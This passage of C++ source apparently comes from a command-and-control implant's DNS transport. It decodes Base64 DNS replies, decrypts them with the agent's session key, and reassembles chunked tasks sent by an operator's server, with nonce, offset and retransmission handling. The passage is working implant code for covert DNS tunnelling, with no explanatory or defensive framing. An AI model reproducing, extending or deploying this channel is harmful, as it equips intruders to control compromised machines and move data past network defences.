            return;
        }

        BYTE binBuf[1024];
        int binLen = DnsCodec::Base64Decode((const CHAR*)respBuf, respSize, binBuf, sizeof(binBuf));
        if (binLen <= 0) {
            ResetDownload();
            return;
        }

        BYTE* plainChunk = NULL;
        ULONG plainChunkSize = 0;
        if (!DecryptSessionData(binBuf, (ULONG)binLen, g_Agent->SessionKey, &plainChunk, &plainChunkSize)) {
            ResetDownload();
            return;
        }
        if (plainChunkSize > sizeof(binBuf)) {
            MemFreeLocal((LPVOID*)&plainChunk, plainChunkSize);
            ResetDownload();
            return;
        }
        memcpy(binBuf, plainChunk, plainChunkSize);
        binLen = (int)plainChunkSize;
        MemFreeLocal((LPVOID*)&plainChunk, plainChunkSize);

        const ULONG headerSize = 8;
        if (binLen > (int)headerSize) {
            ULONG total = ReadBE32(binBuf);
            ULONG offset = ReadBE32(binBuf + 4);
            ULONG chunkLen = binLen - headerSize;

            if (total > kMaxDownloadSize) {
                ResetDownload();
                return;
            }

            if (total > 0 && total <= kMaxDownloadSize && offset < total) {
                // Extract task nonce from first chunk (if this is offset 0)
                ULONG chunkTaskNonce = 0;
                if (offset == 0 && chunkLen >= 9)
                    chunkTaskNonce = ReadLE32(binBuf + headerSize + 1);

                // Determine if this is a new task or continuation
                BOOL isNewTask = FALSE;
                BOOL isValidContinuation = FALSE;

                if (!this->downBuf || this->downTotal == 0) {
                    // No current download - this must be a new task
                    isNewTask = TRUE;
                }
                else if (this->downTotal != total) {
                    // Different total size - definitely a new task
                    isNewTask = TRUE;
                }
                else if (offset == 0 && chunkTaskNonce != 0) {
                    // Offset 0 chunk with nonce - check if it's a new task
                    if (chunkTaskNonce != this->downTaskNonce) {
                        // Different nonce - new task
                        isNewTask = TRUE;
                    }
                    else if (this->downFilled > 0) {
                        // Same nonce but we already have data - this is a retransmission
                        // Ignore if we've already acked this
                        if (this->downAckOffset > 0) {
                            return;
                        }
                    }
                }
                else {
                    // Continuation chunk - validate offset
                    isValidContinuation = TRUE;
                }

                // Handle offset mismatch for continuation chunks
                if (isValidContinuation && offset != reqOffset) {
                    // Server sent different offset than we requested
                    if (offset == 0 && chunkLen >= 9) {
                        // Server is starting a new task - extract and check nonce
                        ULONG newNonce = ReadLE32(binBuf + headerSize + 1);

                        if (newNonce != 0 && newNonce != this->downTaskNonce) {
                            // New task started - reset and accept
                            ResetDownload();
                            isNewTask = TRUE;
                            chunkTaskNonce = newNonce;
                        }
                        else {
                            // Same task but server is resending from start - something wrong
                            // Request the offset we actually need by returning
                            return;
                        }
                    }
                    else if (offset < reqOffset) {
                        // Server sent an earlier offset - data we already have, ignore
                        return;
                    }
                    else {
                        // Server sent a later offset - we're missing data, request resend
                        // by not processing this and waiting for correct offset
                        return;
                    }
                }

                // Initialize new download buffer if needed
                if (isNewTask) {
                    if (this->downBuf && this->downTotal)
                        MemFreeLocal((LPVOID*)&this->downBuf, this->downTotal);

                    this->downBuf = (BYTE*)MemAllocLocal(total);
                    if (!this->downBuf) {
                        this->downTotal = 0;
                        this->downFilled = 0;
                        return;
                    }
                    this->downTotal = total;
                    this->downFilled = 0;
                    this->downAckOffset = 0;
                    if (offset == 0 && chunkTaskNonce != 0)
                        this->downTaskNonce = chunkTaskNonce;

                    // For new task, we must start at offset 0
                    if (offset != 0)
                        return;
                }

                // Copy chunk data to buffer
                ULONG end = offset + chunkLen;
                if (end > total)
                    end = total;
                ULONG n = end - offset;
                memcpy(this->downBuf + offset, binBuf + headerSize, n);

                // Update progress
                if (offset + n > this->downFilled)
                    this->downFilled = offset + n;
                this->downAckOffset = this->downFilled;

                if (this->downFilled >= this->downTotal)
                    FinalizeDownload();
                return;
            }
        }

        if (binLen > (int)headerSize) {
            ResetDownload();
            return;
        }

        this->recvData = (BYTE*)MemAllocLocal(binLen);
        if (!this->recvData)
            return;
        memcpy(this->recvData, binBuf, binLen);
        this->recvSize = (int)binLen;
    }
    else {
        // GET request failed - increment failure counter
        this->lastQueryOk = FALSE;
        this->consecutiveFailures++;

        if (this->consecutiveFailures >= 5) {
            this->hasPendingTasks = FALSE;
            this->downAckOffset = 0;
        }
    }
}

BYTE* ConnectorOpenMalleableDNS::RecvData()
{
    return this->recvData;
}

int ConnectorOpenMalleableDNS::RecvSize()
{
    return this->recvSize;
}

void ConnectorOpenMalleableDNS::RecvClear()
{
    if (this->recvData) {
        MemFreeLocal((LPVOID*)&this->recvData, (ULONG)this->recvSize);
        this->recvData = NULL;
        this->recvSize = 0;
    }
}

BOOL ConnectorOpenMalleableDNS::HasPendingOutput()
{
    return (this->pendingUpload != NULL && this->pendingUploadSize > 0);
}

BOOL ConnectorOpenMalleableDNS::IsBusy() const
{
    return (this->downBuf != NULL) || this->hasPendingTasks || (this->pendingUpload != NULL && this->pendingUploadSize > 0);
}
